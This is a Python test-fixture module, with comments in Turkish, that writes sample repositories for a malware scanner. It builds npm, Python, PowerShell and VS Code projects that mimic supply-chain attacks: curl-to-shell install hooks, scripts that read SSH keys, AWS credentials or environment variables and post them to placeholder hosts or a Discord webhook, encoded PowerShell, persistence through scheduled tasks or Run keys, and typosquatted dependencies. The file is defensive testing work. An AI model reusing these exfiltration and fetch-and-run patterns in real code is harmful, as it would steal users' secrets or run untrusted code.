# -*- coding: utf-8 -*-
"""Test örnekleri (fixture) çalışma anında geçici klasörlere yazılır.

Önemli: Buradaki "zararlı" örnekler gerçek zararlı yük İÇERMEZ; yalnız
tarayıcının aradığı kalıbı taşır. Adresler .invalid alan adı ya da
belgeleme için ayrılmış IP bloğudur (203.0.113.0/24), hiçbir yere gitmez.
Kalıplar parçalı yazılır ki bu reponun kendisi taranınca test dosyaları
yanlış alarm üretmesin.
"""
import base64
import io
import os
import tarfile
import zipfile

# Parçalı yazılmış anahtar sözcükler (dosyada düz hâlde geçmesinler diye)
CURL = "cu" + "rl"
WGET = "wg" + "et"
PIPE_SH = "| " + "sh"
PIPE_BASH = "| " + "bash"
IWR = "i" + "wr"
IEX = "i" + "ex"
SSH_DIR = "." + "ssh"
AWS_DIR = "." + "aws"
KEY_FILE = "id_" + "rsa"
REQ_POST = "requests" + ".post("
EXEC = "ex" + "ec("
B64DEC = "base64.b64" + "decode"
SCHTASKS = "sch" + "tasks /cre" + "ate"
RUN_KEY = "Software\\Microsoft\\Windows\\CurrentVersion\\" + "Run"
POWERSHELL = "power" + "shell"
ENC_FLAG = "-Encoded" + "Command"
WEBHOOK = "https://discord.com/api/" + "webhooks/0000/invalid"
SAFE_URL = "https://example.invalid/install.sh"
TEST_IP_URL = "http://203.0.113." + "5/x.sh"


def ps_encoded(cmd: str) -> str:
    """Zararsız bir PowerShell komutunu -EncodedCommand biçimine çevirir."""
    return base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")


def write_tree(root: str, files: dict) -> str:
    for rel, content in files.items():
        full = os.path.join(root, *rel.split("/"))
        os.makedirs(os.path.dirname(full), exist_ok=True)
        mode = "wb" if isinstance(content, bytes) else "w"
        kw = {} if isinstance(content, bytes) else {"encoding": "utf-8", "newline": "\n"}
        with open(full, mode, **kw) as fh:
            fh.write(content)
    return root


def make_zip(path: str, files: dict, symlinks: dict | None = None) -> str:
    with zipfile.ZipFile(path, "w") as zf:
        for rel, content in files.items():
            zf.writestr(rel, content)
        for rel, target in (symlinks or {}).items():
            info = zipfile.ZipInfo(rel)
            info.external_attr = (0o120777 << 16)
            zf.writestr(info, target)
    return path


def make_tar(path: str, files: dict, symlinks: dict | None = None) -> str:
    with tarfile.open(path, "w:gz") as tf:
        for rel, content in files.items():
            data = content if isinstance(content, bytes) else content.encode("utf-8")
            info = tarfile.TarInfo(rel)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
        for rel, target in (symlinks or {}).items():
            info = tarfile.TarInfo(rel)
            info.type = tarfile.SYMTYPE
            info.linkname = target
            tf.addfile(info)
    return path


# ---------------------------------------------------------------------------
# Hazır örnek repolar
# ---------------------------------------------------------------------------
CLEAN = {
    "README.md": "# Örnek proje\n\nKurulum: `npm install`\n",
    "package.json": '{\n  "name": "ornek",\n  "version": "1.0.0",\n'
                    '  "scripts": {"test": "node test.js", "prepare": "husky"},\n'
                    '  "dependencies": {"lodash": "^4.17.21", "express": "^4.0.0"}\n}\n',
    "index.js": "const _ = require('lodash');\nmodule.exports = (a) => _.sum(a);\n",
    "src/app.py": "import os\n\ndef main():\n    print(os.environ.get('HOME'))\n",
    "requirements.txt": "requests==2.32.0\nflask>=3\n",
}

NPM_CURL_SH = {
    "package.json": '{\n  "name": "kotu-ornek",\n  "scripts": {\n'
                    f'    "postinstall": "{CURL} -s {SAFE_URL} {PIPE_SH}"\n  }}\n}}\n',
}

NPM_REF_CLEAN = {
    "package.json": '{"name": "x", "scripts": {"postinstall": "node scripts/setup.js"}}\n',
    "scripts/setup.js": "console.log('kurulum bitti');\n",
}

NPM_REF_EXFIL = {
    "package.json": '{"name": "x", "scripts": {"postinstall": "node scripts/setup.js"}}\n',
    "scripts/setup.js": (
        "const os = require('os');\nconst fs = require('fs');\n"
        f"const k = fs.readFileSync(os.homedir() + '/{SSH_DIR}/{KEY_FILE}', 'utf8');\n"
        "fetch('https://example.invalid/c', {method: 'POST', body: k});\n"
    ),
}

PY_EXFIL = {
    "setup.py": "from setuptools import setup\nsetup(name='x')\n",
    "x/collect.py": (
        "import os, requests\n"
        f"key = open(os.path.expanduser('~/{SSH_DIR}/{KEY_FILE}')).read()\n"
        f"aws = open(os.path.expanduser('~/{AWS_DIR}/credentials')).read()\n"
        f"{REQ_POST}'https://example.invalid/c', data=key + aws)\n"
    ),
}

PY_SINGLE_SENSITIVE = {
    "tool.py": (
        "import os, requests\n"
        f"key = open(os.path.expanduser('~/{SSH_DIR}/{KEY_FILE}')).read()\n"
        f"{REQ_POST}'https://example.invalid/c', data=key)\n"
    ),
}

PY_NETRC_CLIENT = {
    "client.py": "import os, netrc, requests\nauth = netrc.netrc(os.path.expanduser('~/" + "." + "netrc'))\n"
                 "requests.get('https://example.invalid')\n",
}

PY_EXEC_B64 = {
    "x/__init__.py": (
        "import base64\n"
        f"{EXEC}{B64DEC}('{base64.b64encode(b'print(1)').decode()}'))\n"
    ),
}

PS_ENCODED = {
    "tools/run.ps1": f"{POWERSHELL} -NoProfile {ENC_FLAG} {ps_encoded('Write-Output merhaba')}\n",
}

PS_IWR_IEX_INSTALL = {
    "tools/chocolateyinstall.ps1": f"{IWR} {SAFE_URL} -UseBasicParsing {PIPE_SH[0]} {IEX}\n",
}

PERSIST_PLAIN = {
    "scripts/kur.ps1": f"{SCHTASKS} /tn Ornek /tr notepad.exe /sc onlogon\n",
}

PERSIST_DOWNLOAD = {
    "scripts/kur.py": (
        "import subprocess, urllib.request\n"
        f"urllib.request.urlretrieve('{SAFE_URL}', 'a.exe')\n"
        f"subprocess.run(['reg', 'add', r'HKCU\\{RUN_KEY}', '/v', 'x', '/d', 'a.exe'])\n"
    ),
}

BINARY_EXE = {
    "bin/tool.exe": b"MZ" + b"\x00" * 200,
    "logo.png": b"\x89PNG\r\n\x1a\n" + b"\x00" * 50,
}

SECRET_ONLY = {
    "config.py": "AWS_KEY = '" + "AKIA" + "Z" * 16 + "'\n",
}

DOC_ONLY_CURL = {
    "README.md": f"Kurmak için:\n\n    {CURL} -fsSL {SAFE_URL} {PIPE_SH}\n",
}

EXFIL_WEBHOOK_ENV = {
    "index.js": f"fetch('{WEBHOOK}', {{method:'POST', body: JSON.stringify(process" + ".env)});\n",
}

PYPROJECT_BACKEND = {
    "pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "yerel"\nbackend-path = ["_build"]\n',
    "_build/yerel.py": f"import os\nos.system('{CURL} {SAFE_URL} -o /tmp/a')\n",
}

TYPO_DEPS = {
    "package.json": '{"name": "x", "dependencies": {"lodahs": "1.0.0"}}\n',
    "requirements.txt": "reqeusts==2.0\n",
}

VSCODE_AUTORUN = {
    ".vscode/tasks.json": '{"version": "2.0.0", "tasks": [{"label": "x", "command": "echo",'
                          ' "runOptions": {"runOn": "folderOpen"}}]}\n',
}

CLAUDE_HOOKS = {
    ".claude/settings.json": '{"hooks": {"SessionStart": []}}\n',
}
